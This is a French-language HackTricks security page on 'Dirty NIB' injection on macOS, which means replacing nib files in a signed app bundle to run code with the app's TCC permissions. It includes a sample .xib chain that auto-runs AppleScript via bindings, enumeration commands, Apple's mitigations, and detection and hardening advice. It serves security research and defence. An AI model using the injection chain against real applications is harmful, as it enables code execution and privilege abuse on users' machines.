# <span class="translation-source-anchor" id="macos-dirty-nib"></span>NIB malveillant sous macOS

{{#include ../../../banners/hacktricks-training.md}}

Un NIB malveillant consiste à détourner des fichiers Interface Builder (.xib/.nib) au sein du bundle d’une application macOS signée afin d’exécuter une logique contrôlée par un attaquant dans le processus ciblé, et ainsi d’hériter de ses droits d’accès et de ses autorisations TCC. Cette technique a été documentée à l’origine par xpn (MDSec), puis généralisée et considérablement approfondie par Sector7, qui a également présenté les mesures d’atténuation d’Apple dans macOS 13 Ventura et macOS 14 Sonoma.<sup>[[1]](#references)[[2]](#references)</sup> Pour en savoir plus et approfondir le sujet, consultez les références à la fin.

> En bref
> • Avant macOS 13 Ventura : le remplacement du fichier MainMenu.nib d’un bundle (ou d’un autre nib chargé au démarrage) permettait de manière fiable l’injection de code dans un processus et souvent une élévation de privilèges.  
> • Depuis macOS 13 (Ventura), avec des améliorations dans macOS 14 (Sonoma) : la vérification approfondie au premier lancement, la protection des bundles, les contraintes de lancement (Launch Constraints) et la nouvelle autorisation TCC « Gestion des apps » empêchent en grande partie les applications sans lien de modifier les nibs après le lancement. Des attaques peuvent encore être réalisables dans des cas particuliers (par exemple, des outils du même développeur qui modifient ses propres applications, ou des terminaux auxquels l’utilisateur a accordé l’autorisation Gestion des apps ou l’accès complet au disque).

## <span class="translation-source-anchor" id="what-are-nibxib-files"></span>Que sont les fichiers NIB/XIB ?

Les fichiers nib (abréviation de NeXT Interface Builder) sont des graphes d’objets d’interface sérialisés utilisés par les applications AppKit. Les versions modernes de Xcode stockent les fichiers XML .xib modifiables, qui sont compilés en .nib lors de la compilation. Une application classique charge son interface principale via `NSApplicationMain()`, qui lit la clé `NSMainNibFile` du fichier Info.plist de l’application et instancie le graphe d’objets à l’exécution.

Points clés qui rendent l’attaque possible :
- Le chargement d’un NIB instancie des classes Objective‑C arbitraires sans qu’elles aient à se conformer à NSSecureCoding (le chargeur de nibs d’Apple utilise `init`/`initWithFrame:` si `initWithCoder:` n’est pas disponible).
- Les liaisons Cocoa peuvent être détournées pour appeler des méthodes lors de l’instanciation des nibs, y compris des appels en chaîne ne nécessitant aucune interaction de l’utilisateur.


## <span class="translation-source-anchor" id="dirty-nib-injection-process-attacker-view"></span>Processus d’injection d’un NIB malveillant (du point de vue de l’attaquant)

La procédure classique avant Ventura :
1) Créer un fichier .xib malveillant
- Ajouter un objet `NSAppleScript` (ou d’autres classes « gadget », comme `NSTask`).
- Ajouter un `NSTextField` dont le titre contient la charge utile (par exemple, un script AppleScript ou des arguments de commande).
- Ajouter un ou plusieurs objets `NSMenuItem`, reliés par des liaisons à des méthodes de l’objet cible.

2) Déclenchement automatique, sans clic de l’utilisateur
- Utiliser des liaisons pour définir la cible et le sélecteur d’un élément de menu, puis appeler la méthode privée `_corePerformAction` afin que l’action se déclenche automatiquement au chargement du nib. L’utilisateur n’a donc pas besoin de cliquer sur un bouton.

Exemple minimal d’une chaîne à déclenchement automatique dans un fichier .xib (abrégé par souci de clarté) :
```xml
<objects>
  <customObject id="A1" customClass="NSAppleScript"/>
  <textField id="A2" title="display dialog \"PWND\""/>
  <!-- Menu item that will call -initWithSource: on NSAppleScript with A2.title -->
  <menuItem id="C1">
    <connections>
      <binding name="target" destination="A1"/>
      <binding name="selector" keyPath="initWithSource:"/>
      <binding name="Argument" destination="A2" keyPath="title"/>
    </connections>
  </menuItem>
  <!-- Menu item that will call -executeAndReturnError: on NSAppleScript -->
  <menuItem id="C2">
    <connections>
      <binding name="target" destination="A1"/>
      <binding name="selector" keyPath="executeAndReturnError:"/>
    </connections>
  </menuItem>
  <!-- Triggers that auto‑press the above menu items at load time -->
  <menuItem id="T1"><connections><binding keyPath="_corePerformAction" destination="C1"/></connections></menuItem>
  <menuItem id="T2"><connections><binding keyPath="_corePerformAction" destination="C2"/></connections></menuItem>
</objects>
```
Cela permet d’exécuter du code AppleScript arbitraire dans le processus ciblé au chargement du nib.<sup>[[1]](#references)</sup> Les chaînes avancées peuvent :
- Instanciez des classes AppKit arbitraires (p. ex. `NSTask`) et appelez des méthodes sans argument comme `-launch`.
- Appelez des sélecteurs arbitraires avec des arguments objet à l’aide de l’astuce de liaison ci-dessus.
- Chargez AppleScriptObjC.framework pour établir une passerelle vers Objective‑C et même appeler certaines API C.
- Sur les anciens systèmes qui incluent encore Python.framework, établissez une passerelle vers Python, puis utilisez `ctypes` pour appeler des fonctions C arbitraires (recherches de Sector7).<sup>[[2]](#references)</sup>

3) Remplacer le nib de l’app
- Copiez target.app vers un emplacement accessible en écriture, remplacez, par exemple, `Contents/Resources/MainMenu.nib` par le nib malveillant, puis lancez target.app. Avant Ventura, après une première vérification par Gatekeeper, les lancements suivants n’effectuaient que des contrôles superficiels de la signature : les ressources non exécutables (comme les fichiers .nib) n’étaient donc pas vérifiées à nouveau.

Exemple de charge utile AppleScript pour un test visible :
```applescript
set theDialogText to "PWND"
display dialog theDialogText
```


## <span class="translation-source-anchor" id="modern-macos-protections-venturamontereysonomasequoia"></span>Protections des versions récentes de macOS (Ventura/Monterey/Sonoma/Sequoia)

Apple a introduit plusieurs mesures d’atténuation systémiques qui réduisent considérablement la viabilité de Dirty NIB dans les versions récentes de macOS :<sup>[[2]](#references)</sup>
- Vérification approfondie au premier lancement et protection des bundles (macOS 13 Ventura)
  - Au premier lancement de toute app (qu’elle soit ou non mise en quarantaine), une vérification approfondie de la signature porte sur toutes les ressources du bundle. Ensuite, le bundle est protégé : seules les apps du même développeur (ou explicitement autorisées par l’app) peuvent modifier son contenu. Les autres apps ont besoin de la nouvelle autorisation TCC « Gestion des apps » pour écrire dans le bundle d’une autre app.
- Contraintes de lancement (macOS 13 Ventura)
  - Les apps fournies avec le système ou par Apple ne peuvent pas être copiées ailleurs puis lancées ; cela rend impossible l’approche consistant à « copier dans /tmp, modifier, puis exécuter » pour les apps du système d’exploitation.
- Améliorations dans macOS 14 Sonoma
  - Apple a renforcé la Gestion des apps et corrigé des contournements connus (p. ex. CVE‑2023‑40450) signalés par Sector7. Python.framework avait été supprimé auparavant (macOS 12.3), rompant certaines chaînes d’escalade de privilèges.
- Modifications de Gatekeeper et de la quarantaine
  - Pour une analyse plus générale de Gatekeeper, de la provenance et des modifications de l’évaluation qui ont eu une incidence sur cette technique, consultez la page indiquée ci-dessous.

> Conséquence pratique
> • Sur Ventura et les versions ultérieures, vous ne pouvez généralement pas modifier le fichier .nib d’une app tierce, sauf si votre processus dispose de l’autorisation Gestion des apps ou est signé avec le même Team ID que la cible (par exemple, des outils de développement).  
> • Accorder l’autorisation Gestion des apps ou Accès complet au disque aux shells/terminaux rouvre de fait cette surface d’attaque pour tout ce qui peut exécuter du code dans le contexte de ce terminal.


### <span class="translation-source-anchor" id="addressing-launch-constraints"></span>Gérer les contraintes de lancement

À partir de Ventura, les contraintes de lancement empêchent l’exécution de nombreuses apps Apple depuis des emplacements autres que leur emplacement par défaut. Si vous vous appuyiez sur des méthodes antérieures à Ventura, comme copier une app Apple dans un répertoire temporaire, modifier `MainMenu.nib`, puis la lancer, sachez que cela ne fonctionnera pas sous la version 13.0 ou ultérieure.


## <span class="translation-source-anchor" id="enumerating-targets-and-nibs-useful-for-research--legacy-systems"></span>Énumérer les cibles et les nibs (utile pour la recherche et les anciens systèmes)

- Localiser les apps dont l’interface repose sur des nibs :
```bash
find /Applications -maxdepth 2 -name Info.plist -exec sh -c \
  'for p; do if /usr/libexec/PlistBuddy -c "Print :NSMainNibFile" "$p" >/dev/null 2>&1; \
   then echo "[+] $(dirname "$p") uses NSMainNibFile=$( /usr/libexec/PlistBuddy -c "Print :NSMainNibFile" "$p" )"; fi; done' sh {} +
```
- Rechercher des ressources nib candidates dans un bundle :
```bash
find target.app -type f \( -name "*.nib" -o -name "*.xib" \) -print
```
- Vérifier en profondeur les signatures de code (échouera si vous avez modifié des ressources sans les signer à nouveau) :
```bash
codesign --verify --deep --strict --verbose=4 target.app
```

> Remarque : sur les versions récentes de macOS, la protection des bundles et TCC vous empêcheront également d’écrire dans le bundle d’une autre app sans autorisation appropriée.


## <span class="translation-source-anchor" id="detection-and-dfir-tips"></span>Conseils de détection et d’investigation numérique

- Surveillance de l’intégrité des fichiers des ressources du bundle
  - Surveillez les changements de mtime/ctime de `Contents/Resources/*.nib` et des autres ressources non exécutables des apps installées.
- Journaux unifiés et comportement des processus
  - Surveillez l’exécution inattendue d’AppleScript dans les apps graphiques, ainsi que les processus qui chargent AppleScriptObjC ou Python.framework. Exemple :
    ```bash
    log stream --info --predicate 'processImagePath CONTAINS[cd] ".app/Contents/MacOS/" AND (eventMessage CONTAINS[cd] "AppleScript" OR eventMessage CONTAINS[cd] "loadAppleScriptObjectiveCScripts")'
    ```
- Évaluations proactives
  - Exécutez régulièrement `codesign --verify --deep` sur les apps critiques afin de vérifier l’intégrité de leurs ressources.
- Contexte des privilèges
  - Auditez les utilisateurs et processus disposant des autorisations TCC « Gestion des apps » ou « Accès complet au disque » (en particulier les terminaux et les agents de gestion). Retirer ces autorisations des shells à usage général empêche de réactiver facilement les attaques de type Dirty NIB.


## <span class="translation-source-anchor" id="defensive-hardening-developers-and-defenders"></span>Renforcement des défenses (développeurs et défenseurs)

- Privilégiez les interfaces utilisateur programmatiques ou limitez les éléments instanciés à partir des nibs. Évitez d’inclure des classes puissantes (par exemple, `NSTask`) dans les graphes de nibs et évitez les liaisons qui invoquent indirectement des sélecteurs sur des objets arbitraires.
- Adoptez le runtime renforcé avec la validation des bibliothèques (déjà standard pour les apps modernes). Bien que cela n’empêche pas à lui seul l’injection de nibs, il bloque le chargement facile de code natif et oblige les attaquants à se limiter à des charges utiles de script.
- Ne demandez pas et ne dépendez pas d’autorisations étendues de gestion des apps dans les outils à usage général. Si la gestion des apps est nécessaire pour le MDM, séparez ce contexte des shells utilisés par les utilisateurs.
- Vérifiez régulièrement l’intégrité du bundle de votre app et faites en sorte que ses mécanismes de mise à jour rétablissent automatiquement les ressources du bundle.


## <span class="translation-source-anchor" id="related-reading-in-hacktricks"></span>Articles connexes dans HackTricks

Pour en savoir plus sur Gatekeeper, la quarantaine et les changements de provenance qui affectent cette technique :

{{#ref}}
../macos-security-protections/macos-gatekeeper.md
{{#endref}}


## <span class="translation-source-anchor" id="references"></span>Références

- [1] [xpn – DirtyNIB (article original avec l’exemple de Pages)](https://blog.xpnsec.com/dirtynib/)
- [2] [Sector7 – Mettre l’injection de processus en lumière : exploiter toutes les apps macOS à l’aide de fichiers nib (5 avril 2024)](https://sector7.computest.nl/post/2024-04-bringing-process-injection-into-view-exploiting-all-macos-apps-using-nib-files/)

{{#include ../../../banners/hacktricks-training.md}}
